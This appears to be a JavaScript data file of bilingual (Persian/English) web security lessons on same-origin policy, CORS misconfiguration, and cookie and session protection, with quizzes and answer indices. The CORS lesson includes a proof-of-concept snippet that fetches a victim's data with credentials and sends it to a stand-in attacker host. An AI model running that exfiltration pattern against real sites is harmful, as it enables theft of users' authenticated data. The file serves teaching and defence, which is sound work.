/* ==========================================================================
   CYBER HASHIRA ACADEMY — Rank 2: Apprentice Lessons
   Web Architecture, Browser Security Models, Cookies, Sessions & Auth
   ========================================================================== */

export const APPRENTICE_LESSONS = [
  {
    id: 'lesson_browser_same_origin',
    rank: 2,
    moduleId: 'mod_web_architecture',
    titleFa: 'سیاست مبدا یکسان (SOP) و مکانیسم اشتراک منابع (CORS)',
    titleEn: 'Same-Origin Policy (SOP) & Cross-Origin Resource Sharing (CORS)',
    estimatedMinutes: 55,
    prerequisites: ['lesson_http_internals'],
    objectivesFa: [
      'تعریف ریاضی و ساختاری مبدا (Origin = Protocol + Host + Port)',
      'درک محدوده امنیتی SOP و آنچه مرورگر مسدود می‌کند در برابر آنچه اجازه می‌دهد',
      'تحلیل آسیب‌پذیری‌های ناشی از هدرهای سست CORS مانند Access-Control-Allow-Origin: * با Credentials'
    ],
    objectivesEn: [
      'Define Origin formally: Schema, Host, and Port',
      'Understand SOP boundaries and cross-origin read vs write permissions',
      'Audit misconfigured CORS headers allowing authenticated data exfiltration'
    ],
    terminology: [
      { term: 'Origin', defFa: 'سه‌گانه پروتکل، نام میزبان و شماره پورت که هویت امنیتی یک سند وب را تشکیل می‌دهد' },
      { term: 'Preflight Request (OPTIONS)', defFa: 'درخواست مقدماتی که مرورگر پیش از ارسال درخواست‌های پیچیده Cross-Origin برای بررسی مجوز سرور ارسال می‌کند' },
      { term: 'Access-Control-Allow-Credentials', defFa: 'هدری که به مرورگر اجازه می‌دهد کوکی‌ها و توکن‌های احراز هویت را در درخواست‌های بین‌مبدا ارسال و پاسخ را بخواند' }
    ],
    contentFa: `
### ۱. تعریف سیاست مبدا یکسان (Same-Origin Policy)
سیاست مبدا یکسان (SOP) بنیادی‌ترین مکانیزم امنیتی مرورگرهای وب است. این سیاست تعیین می‌کند که یک سند یا اسکریپت بارگذاری‌شده از یک مبدا، چگونه می‌تواند با منبعی از مبدا دیگر تعامل داشته باشد. دو URL دقیقا در صورتی هم‌مبدا (Same-Origin) محسوب می‌شوند که هر سه مولفه زیر یکسان باشند:
1. پروتکل (Protocol / Scheme): مثلا \`https://\`
2. نام میزبان (Domain / Host): مثلا \`api.target.com\`
3. پورت (Port): مثلا \`443\`

اگر حتی یکی از این سه فاکتور مغایرت داشته باشد (مثلا \`http\` در برابر \`https\` یا \`target.com\` در برابر \`sub.target.com\`)، مرورگر آن را **Cross-Origin** تلقی می‌کند.

### ۲. نحوه عملکرد CORS و آسیب‌پذیری‌های پیکربندی نادرست
مکانیزم CORS یک سازوکار تاییدشده توسط سرور است که محدودیت‌های خواندن SOP را برای مبداهای مشخص کاهش می‌دهد:
- هنگامی که اسکریپت یک دامنه دیگر سعی در واکشی داده‌های حساس کاربر دارد، مرورگر هدر \`Origin\` را ارسال می‌کند.
- سرور در صورت تایید، هدر \`Access-Control-Allow-Origin\` را برمی‌گرداند.
- **خطر بحرانی:** اگر سرور هدر \`Origin\` ارسال‌شده از کلاینت را بدون اعتبارسنجی منعکس کند (\`Origin Reflection\`) و همزمان \`Access-Control-Allow-Credentials: true\` را بازگرداند، هر وب‌سایت مهاجم می‌تواند اطلاعات احراز هویت‌شده قربانی را سرقت نماید!
    `,
    diagram: `
Attacker Site (evil.com)                    Victim API (bank.com)
      |                                              |
      | --- Fetch with Credentials (Origin: evil.com) -> |
      |                                              |
      | <-- Responds: Access-Control-Allow-Origin: evil.com
      |     Access-Control-Allow-Credentials: true --|
      |                                              |
[Browser allows evil.com JS to read victim's private bank balance!]
    `,
    codeSnippet: `
// نمونه کد مخرب PoC اکسپلویت پیکربندی ناامن CORS
fetch('https://api.vulnerable-bank.com/user/financial-data', {
  method: 'GET',
  credentials: 'include' // ارسال خودکار کوکی‌های قربانی
})
.then(response => response.json())
.then(data => {
  // ارسال داده‌های مسروقه به سرور مهاجم
  navigator.sendBeacon('https://evil-hacker.com/log', JSON.stringify(data));
});
    `,
    securityScenario: `
**سناریوی گزارش باگ بانتی:** در یک برنامه باگ بانتی بانکی، اندپوینت پروفایل کاربر دارای هدر بازتابنده بود:
سرور با هر مقداری در هدر \`Origin: https://attacker.com\` هدر \`Access-Control-Allow-Origin: https://attacker.com\` را به همراه \`Access-Control-Allow-Credentials: true\` برمی‌گرداند. مهاجم توانست با بارگذاری یک صفحه مخرب، کلیدهای محرمانه و اطلاعات هویتی تمامی مراجعین را در مرورگرشان بدون هیچ تعاملی استخراج کند (Severity: High / CVSS: 8.1).
    `,
    commonMistakes: [
      'تصور اینکه SOP مانع از ارسال درخواست (Write) می‌شود؛ در واقع SOP مانع خواندن (Read) پاسخ توسط اسکریپت است.',
      'استفاده از عبارت منظم ناصحیح نظیر \`Origin: /target.com/\` که به دامنه‌هایی مانند \`attacker-target.com\` اجازه عبور می‌دهد.',
      'قرار دادن \`null\` در لیست مجاز CORS که مهاجم می‌تواند از درون Sandboxed iframe آن را شبیه‌سازی کند.'
    ],
    defensiveRecommendations: [
      'استفاده از لیست سفید صریح (Strict Whitelist) از دامنه‌های مورد اعتماد به جای انعکاس پویای هدر Origin.',
      'عدم فعال‌سازی \`Access-Control-Allow-Credentials: true\` مگر در صورت ضرورت مطلق معماری.',
      'ممنوعیت مطلق قرار دادن مقدار \`null\` در هدرهای پاسخ CORS.'
    ],
    knowledgeCheck: [
      {
        question: 'کدام جفت از URLهای زیر بر اساس قانون SOP هم‌مبدا (Same-Origin) محسوب می‌شوند؟',
        options: [
          'https://example.com:443 و http://example.com:80',
          'https://api.example.com و https://example.com',
          'https://example.com/page1 و https://example.com/api/v2',
          'https://example.com:8080 و https://example.com:8443'
        ],
        correctIndex: 2,
        explanation: 'هر دو URL دارای پروتکل یکسان (https)، دامنه یکسان (example.com) و پورت یکسان (443 پیش‌فرض) هستند. تغییر در مسیر (Path) نقض مبدا نیست.'
      }
    ],
    practicalExercises: [
      'بررسی هدرهای CORS یک وب‌سایت با دستور `curl -H "Origin: https://evil.com" -I https://httpbin.org/get` و تحلیل پاسخ.'
    ],
    references: [
      { title: 'MDN Web Docs - Same-Origin Policy', url: 'https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy' },
      { title: 'PortSwigger Academy - CORS Vulnerabilities', url: 'https://portswigger.net/web-security/cors' }
    ],
    completionCriteria: 'آشنایی عمیق با قوانین سه‌گانه Origin و پاسخ موفق به آزمون ارزیابی.'
  },
  {
    id: 'lesson_session_cookies',
    rank: 2,
    moduleId: 'mod_auth_sessions',
    titleFa: 'امنیت نشست، کوکی‌ها و پرچم‌های محافظتی',
    titleEn: 'Session Management, Cookies & Protective Flags',
    estimatedMinutes: 50,
    prerequisites: ['lesson_browser_same_origin'],
    objectivesFa: [
      'تحلیل چرخه حیات Session ID و الزامات تصادفی بودن رمزنگاری (CSPRNG)',
      'بررسی عملکرد پرچم‌های Secure، HttpOnly و گزینه‌های SameSite (Strict, Lax, None)',
      'شناسایی آسیب‌پذیری تثبیت نشست (Session Fixation) و مهار آن'
    ],
    objectivesEn: [
      'Analyze session lifecycle and cryptographic randomness requirements (CSPRNG)',
      'Inspect Secure, HttpOnly, and SameSite (Strict, Lax, None) cookie attributes',
      'Identify and remediate Session Fixation vulnerabilities upon login'
    ],
    terminology: [
      { term: 'HttpOnly', defFa: 'پرچمی در کوکی که دسترسی کدهای جاوااسکریپت (document.cookie) را مسدود کرده و از سرقت آن در حملات XSS جلوگیری می‌کند' },
      { term: 'Session Fixation', defFa: 'حمله‌ای که در آن مهاجم شناسه نشست مشخصی را پیش از لاگین به کاربر تحمیل کرده و پس از احراز هویت از همان شناسه استفاده می‌کند' }
    ],
    contentFa: `
### ۱. ساختار کوکی‌های احراز هویت
کوکی‌ها قطعات کوچک داده‌ای هستند که توسط سرور از طریق هدر \`Set-Cookie\` برای مرورگر ارسال شده و در درخواست‌های بعدی به صورت خودکار بازگردانده می‌شوند.
یک کوکی استاندارد و امن باید دارای ساختار زیر باشد:
\`\`\`http
Set-Cookie: session_id=abc123xyz...; Secure; HttpOnly; SameSite=Lax; Path=/; Max-Age=3600
\`\`\`

### ۲. پرچم‌های امنیتی سه‌گانه کوکی
1. **Secure:** به مرورگر دستور می‌دهد که کوکی را صرفا از طریق کانال‌های رمزنگاری‌شده HTTPS ارسال کند و از نشت آن در شبکه‌های Wi-Fi ناامن جلوگیری نماید.
2. **HttpOnly:** مفسر جاوااسکریپت در مرورگر را از خواندن یا نوشتن کوکی از طریق \`document.cookie\` محروم می‌سازد. این اقدام دفاعی کلیدی در برابر سرقت سشن در زمان بروز باگ‌های XSS است.
3. **SameSite:** نحوه ارسال کوکی در درخواست‌های Cross-Site را تنظیم می‌کند:
   - \`Strict\`: کوکی تحت هیچ شرایطی در درخواست‌های ارسال‌شده از سایت‌های دیگر فرستاده نمی‌شود.
   - \`Lax\`: کوکی در ناوبری‌های سطح بالا (Top-level Navigation) با متد GET فرستاده می‌شود اما در فرم‌های POST یا تگ‌های ایمیج و اسکریپت ارسال نمی‌گردد.
   - \`None\`: کوکی در تمام درخواست‌های بین سایتی ارسال می‌شود (الزام استفاده همزمان از Secure).
    `,
    diagram: `
Client (Browser)                                Web Server
      |                                              |
      | --- POST /login (Valid Credentials) ------> |
      |                                              |
      | <-- 200 OK + Set-Cookie: sid=XYZ;            |
      |              HttpOnly; Secure; SameSite=Lax |
      |                                              |
(Browser safely stores sid in protected cookie jar)
    `,
    codeSnippet: `
// نمونه تنظیم صحیح کوکی نشست امن در فریم‌ورک Express / Node.js
res.cookie('sessionId', token, {
  httpOnly: true,     // مسدودسازی دسترسی JS
  secure: true,       // ارسال صرفا روی HTTPS
  sameSite: 'lax',    // محافظت در برابر CSRF در رفتارهای معمول
  maxAge: 3600000,    // انقضا بعد از ۱ ساعت
  path: '/'
});
    `,
    securityScenario: `
**سناریوی Session Fixation:** یک وب‌سایت در صفحه لاگین یک شناسه کوکی تولید می‌کرد و پس از ورود کاربر، همان شناسه را حفظ می‌نمود. مهاجم ابتدا لینکی با کوکی ست‌شده برای قربانی فرستاد. پس از لاگین قربانی با مشخصات خود، مهاجم از شناسه قبلی استفاده کرده و بدون داشتن رمز عبور به پنل مدیریتی دسترسی یافت!
**راه‌حل دفاعی:** صدور یک \`session_id\` کاملا جدید بلافاصله پس از هرگونه تغییر سطح دسترسی یا ورود موفق.
    `,
    commonMistakes: [
      'ذخیره توکن‌های JWT حساس در LocalStorage مرورگر به جای کوکی‌های HttpOnly (آسیب‌پذیری شدید در برابر هرگونه XSS).',
      'تولید شناسه‌های نشست با توابع تصادفی ضعیف مثل Math.random() به جای توابع رمزنگاری استاندارد crypto.randomBytes.',
      'عدم باطل‌سازی Session در سمت سرور هنگام خروج کاربر (Logout).'
    ],
    defensiveRecommendations: [
      'همواره پرچم‌های HttpOnly و Secure را روی تمامی کوکی‌های احراز هویت فعال کنید.',
      'تنظیم SameSite=Lax یا Strict به عنوان سپر اولیه در برابر حملات جعل درخواست (CSRF).',
      'تغییر شناسه سشن بلافاصله پس از لاگین و ابطال کامل نشست در سمت دیتابیس یا کش ردیف.'
    ],
    knowledgeCheck: [
      {
        question: 'کدام پرچم کوکی مانع از خوانده شدن توکن احراز هویت توسط اسکریپت‌های مخرب XSS در document.cookie می‌شود؟',
        options: [
          'Secure',
          'HttpOnly',
          'SameSite=None',
          'Domain'
        ],
        correctIndex: 1,
        explanation: 'پرچم HttpOnly دسترسی APIهای جاوااسکریپت به کوکی را مسدود می‌کند.'
      }
    ],
    practicalExercises: [
      'کنسول توسعه مرورگر (F12) را در وب‌سایت‌های مختلف باز کنید، به تب Application -> Cookies بروید و پرچم‌های HttpOnly و Secure را ارزیابی نمایید.'
    ],
    references: [
      { title: 'OWASP Session Management Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html' }
    ],
    completionCriteria: 'درک پرچم‌های سه‌گانه و مهار حملات سرقت نشست.'
  }
];
